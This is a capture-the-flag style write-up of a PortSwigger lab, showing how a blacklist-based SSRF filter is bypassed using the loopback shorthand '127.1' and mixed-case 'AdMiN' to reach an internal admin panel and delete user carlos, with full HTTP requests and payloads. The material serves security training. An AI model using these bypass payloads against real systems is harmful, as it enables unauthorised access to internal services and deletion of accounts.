# Lab: SSRF with blacklist-based input filter

### Instructions

This lab has a stock check feature which fetches data from an internal system.

To solve the lab, change the stock check URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`.

The developer has deployed two weak anti-SSRF defenses that you will need to bypass. 

### Solution

Clicking an item and checking the stock we see:

```
POST /product/stock HTTP/1.1
Host: 0a6d002203303de980ee172d00ae0009.web-security-academy.net
Cookie: session=eXJz5EbKwRtIXTJbI0nLjanIELHH9q2R
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a6d002203303de980ee172d00ae0009.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 107
Origin: https://0a6d002203303de980ee172d00ae0009.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

Trying a simple SSRF `stockApi=http://127.0.0.1/admin` we get the response:

```
HTTP/2 400 Bad Request
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 51

"External stock check blocked for security reasons"
```

Trying a variety of payloads (courtesy of: https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Request%20Forgery/) we find that the payload:

```
stockApi=http://127.1
```

Loads the site, but:

```
stockApi=http://127.1/admin
```

Gets us the blocked for security reasons error.

But if we add random capitalization in the word `admin` we find this lets us view the admin panel:

```
stockApi=http://127.1/AdMiN
```

```html
<h1>Users</h1>
<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>
<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete
```

We can delete carlos and solve the lab with:

```
stockApi=http://127.1/AdMiN/delete?username=carlos
```

### Python Solution

See `ssrf_04.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Request_Forgery/SSRF_04_ssrf_with_blacklist-based_input_filter]
└─$ python ssrf_04.py https://0a79003b033ac9f28052f8b400180045.web-security-academy.net/
[*] Performing SSRF to delete user carlos
[+] Lab solved!
```